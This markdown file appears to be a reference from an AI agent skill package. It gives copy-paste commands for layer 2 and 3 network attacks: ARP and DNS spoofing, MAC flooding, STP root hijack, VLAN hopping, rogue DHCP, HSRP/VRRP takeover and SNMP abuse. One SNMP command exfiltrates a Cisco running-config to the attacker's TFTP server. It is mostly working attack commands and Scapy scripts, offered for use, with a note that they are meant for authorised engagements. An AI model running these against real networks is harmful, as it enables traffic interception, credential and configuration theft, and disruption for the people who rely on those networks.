# L2/L3 Network Attack Arsenal — `godmode-network-attacks`

Full copy-paste command set for authorized internal/red-team engagements. `SKILL.md` carries the methodology and curated subset; this file is the long tail. **Lab or written-scope segment only.** L2 attacks are disruptive — go targeted, enable forwarding before taking an on-path role, and restore state on teardown.

Legend: replace `eth0`, IPs, and VLAN/group IDs with engagement values. `<me>` = attacker IP.

---

## 1. Passive recon (no emissions)

```bash
sudo tcpdump -i eth0 -nn -c 1000                                   # baseline chatter
sudo tcpdump -i eth0 -nn -v -s0 'ether[20:2]==0x2000'             # CDP (switch model, mgmt IP, native/voice VLAN)
sudo tcpdump -i eth0 -nn -v 'ether proto 0x88cc'                  # LLDP
sudo tcpdump -i eth0 -nn 'ether[12:2]=0x8100'                    # 802.1Q-tagged frames reaching you
sudo tcpdump -i eth0 -nn 'udp port 67 or udp port 68'            # DHCP (server IP, domain, DNS)
sudo tcpdump -i eth0 -nn 'stp'                                    # STP root/priority
sudo bettercap -iface eth0 -eval "net.probe off; net.recon on; net.show; events.stream on"
sudo netdiscover -p -i eth0                                       # fully passive host discovery
# Wireshark display filters: cdp || lldp || dtp || stp || hsrp || vrrp || glbp || dhcp
```

## 2. ARP cache poisoning / MITM

```bash
# bettercap — targeted, bidirectional, IP-forward handled for you
sudo bettercap -iface eth0 -eval \
 "set arp.spoof.targets 10.0.0.50; set arp.spoof.fullduplex true; set arp.spoof.internal true; arp.spoof on; net.sniff on"
# bettercap caplet: scripted ARP + DNS + sniff with a filter
sudo bettercap -iface eth0 -caplet mitm.cap

# ettercap — targeted MITM between one client and the gateway
sudo ettercap -T -q -i eth0 -M arp:remote /10.0.0.50// /10.0.0.1//
sudo ettercap -T -i eth0 -M arp:remote -w loot.pcap /10.0.0.50// /10.0.0.1//   # write capture

# arpspoof (dsniff) — manual bidirectional poison (remember to forward!)
sudo sysctl -w net.ipv4.ip_forward=1
sudo arpspoof -i eth0 -t 10.0.0.50 10.0.0.1 &      # tell client we are the gw
sudo arpspoof -i eth0 -t 10.0.0.1  10.0.0.50 &     # tell gw we are the client

# Scapy — surgical single-target gratuitous ARP
sudo python3 -c "from scapy.all import *; \
 sendp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(op=2,psrc='10.0.0.1',pdst='10.0.0.50'),loop=1,inter=2,iface='eth0')"

# TEARDOWN: bettercap 'arp.spoof off'; ettercap sends corrective ARP on exit;
#   for arpspoof, re-run with -r or send correct bindings, then disable forwarding.
```

## 3. MAC / CAM table flooding (fail-open sniffing — last resort, noisy)

```bash
sudo macof -i eth0                              # dsniff: flood random src MACs
sudo macof -i eth0 -n 100000                    # bounded burst (time-box it)
sudo tcpdump -i eth0 -nn -w flooded.pcap        # sniff flooded traffic
# Many modern switches rate-limit or err-disable instead of failing open — confirm ROE; can brick cheap switches.
```

## 4. STP root-bridge hijack

```bash
sudo yersinia -G                                # GUI: STP -> "Claiming Root Role"
sudo yersinia stp -attack 4 -interface eth0     # CLI: become root
sudo yersinia stp -attack 5 -interface eth0     # CLI: become root (both own and other)
# Scapy superior BPDU
sudo python3 -c "from scapy.all import *; \
 sendp(Dot3(dst='01:80:c2:00:00:00')/LLC()/STP(rootid=0,bridgeid=0),loop=1,inter=2,iface='eth0')"
# BPDU Guard err-disables your port instantly — check before trying.
```

## 5. VLAN hopping

```bash
# --- Switch spoofing (DTP): access port is dynamic auto/desirable ---
sudo yersinia dtp -attack 1 -interface eth0     # negotiate a trunk (receive all VLANs)
sudo modprobe 8021q
sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip link set eth0.20 up
sudo dhclient eth0.20                           # or set a static addr on VLAN 20
# (legacy) sudo vconfig add eth0 20

# --- Double tagging (802.1Q): one-way into a VLAN when your access VLAN == trunk native VLAN ---
sudo python3 - <<'PY'
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp
pkt = (Ether(dst="ff:ff:ff:ff:ff:ff")
       / Dot1Q(vlan=1)       # outer = trunk native VLAN (stripped by first switch)
       / Dot1Q(vlan=20)      # inner = target VLAN (survives)
       / IP(dst="10.0.20.5") / ICMP())
sendp(pkt, iface="eth0", count=3)
PY
# Replies don't return — suits one-way payloads/callbacks, not interactive sessions. Platform-dependent; verify.
```

## 6. DHCP starvation + rogue DHCP

```bash
# Starve the legitimate pool
sudo yersinia dhcp -attack 1 -interface eth0    # DISCOVER flood (spoofed MACs)
sudo dhcpstarv -i eth0                           # alternative

# Rogue DHCP: hand clients YOU as gateway + DNS
# option 3 = router -> your box ; option 6 = DNS -> your box ; comments must not sit on a \ continuation line
sudo dnsmasq -d -i eth0 \
  --dhcp-range=10.0.0.150,10.0.0.200,12h \
  --dhcp-option=3,10.0.0.254 \
  --dhcp-option=6,10.0.0.254 \
  --dhcp-option=15,corp.local
sudo sysctl -w net.ipv4.ip_forward=1             # forward traffic so clients keep working
# Only affects clients leasing AFTER you start; pair with ARP for existing sessions.
# For the far-less-guarded IPv6 equivalent, see godmode-ipv6-attacks (mitm6).
```

## 7. DNS spoofing (needs an existing on-path position)

```bash
sudo bettercap -iface eth0 -eval \
 "set dns.spoof.domains intranet.corp.local; set dns.spoof.address 10.0.0.254; dns.spoof on; arp.spoof on"
# ettercap etter.dns + dns_spoof plugin (legacy)
#   edit /etc/ettercap/etter.dns:  intranet.corp.local  A  10.0.0.254
sudo ettercap -T -i eth0 -P dns_spoof -M arp:remote /10.0.0.50// /10.0.0.1//
# DNSSEC / DoH/DoT / pinned resolvers defeat this for those flows — confirm LAN resolver use.
```

## 8. FHRP hijack (HSRP / VRRP / GLBP)

```bash
# --- Loki: FHRP attack GUI (HSRP/VRRP/GLBP) ---
sudo loki_gtk.py          # select protocol, inject priority/weight 255 to win election
#   GLBP: Loki injects priority+weight 255 to become AVG

# --- HSRP coup via Scapy (priority 255; default auth text 'cisco') ---
sudo python3 - <<'PY'
from scapy.all import *
pkt = (IP(dst="224.0.0.2")/UDP(sport=1985,dport=1985)
       / HSRP(group=1, priority=255, virtualIP="10.0.0.1")
       / HSRPmd5(authdigest=b"\x00"*16))   # or HSRP with plaintext auth 'cisco'
send(pkt, loop=1, inter=3)
PY

# --- VRRP takeover via Scapy (priority 255) ---
sudo python3 -c "from scapy.all import *; \
 send(IP(dst='224.0.0.18',proto=112)/VRRP(priority=255,addrlist=['10.0.0.1']),loop=1,inter=1)"

# After winning the election: become the gateway path
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE

# --- Crack captured HSRP/GLBP MD5 auth offline ---
sudo tcpdump -i eth0 -nn -w fhrp.pcap 'udp port 1985 or udp port 3222'
#   extract the MD5 auth from fhrp.pcap, then:
john --format=hsrp hsrp_hash.txt
# TEARDOWN: stop injection so the real router re-elects; remove MASQUERADE; disable forwarding.
```

## 9. SNMP abuse (v1/v2c cleartext community strings)

```bash
# Spray common/default communities across a range
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt 10.0.0.0/24
hydra -P communities.txt -v 10.0.0.1 snmp

# Read everything with a valid RO community
snmpwalk -v2c -c public 10.0.0.1                                  # full MIB
snmpwalk -v2c -c public 10.0.0.1 1.3.6.1.2.1.4.22                 # ARP/IP-to-MAC table
snmpwalk -v2c -c public 10.0.0.1 1.3.6.1.2.1.25.4.2.1.2          # running processes (Windows host MIB)
snmp-check -c public 10.0.0.1                                     # parsed users/routes/software
nmap -sU -p161 --script snmp-* 10.0.0.1                           # NSE enum scripts

# RW community: exfil a Cisco running-config to your TFTP server (classic)
#   set up: sudo atftpd --daemon --port 69 /tmp/tftp
snmpset -v2c -c private 10.0.0.1 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.2.123 i 1 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.3.123 i 4 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.4.123 i 1 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.5.123 a "<me>" \
  1.3.6.1.4.1.9.9.96.1.1.1.1.6.123 s "running-config.txt"
# SNMPv3 authPriv defeats all of the above.
```

## 10. bettercap caplet orchestration

```bash
# hstshijack (strip + HSTS-bypass look-alike DNS) — niche vs modern HSTS/preload
sudo bettercap -iface eth0 -caplet hstshijack/hstshijack
# scripted full-MITM caplet (ARP + DNS + sniff with scope filter) — write your own .cap:
cat > mitm.cap <<'CAP'
set arp.spoof.targets 10.0.0.50
set arp.spoof.fullduplex true
set net.sniff.filter "tcp port 80 or tcp port 389 or tcp port 445"
arp.spoof on
net.sniff on
CAP
sudo bettercap -iface eth0 -caplet mitm.cap
```

## 11. Cross-reference

- **Credential capture / NTLM** on a Windows segment: `godmode-relay-poisoning` (LLMNR/NBT-NS/mDNS + ntlmrelayx + coercion, incl. CVE-2025-33073 reflection).
- **IPv6 primary-access** (often the least-guarded path): `godmode-ipv6-attacks` (mitm6 rogue DHCPv6/DNS → relay).
- **TLS interception** once on-path: pair with a proxy; respect HSTS/preload reality (SSL strip is mostly dead).
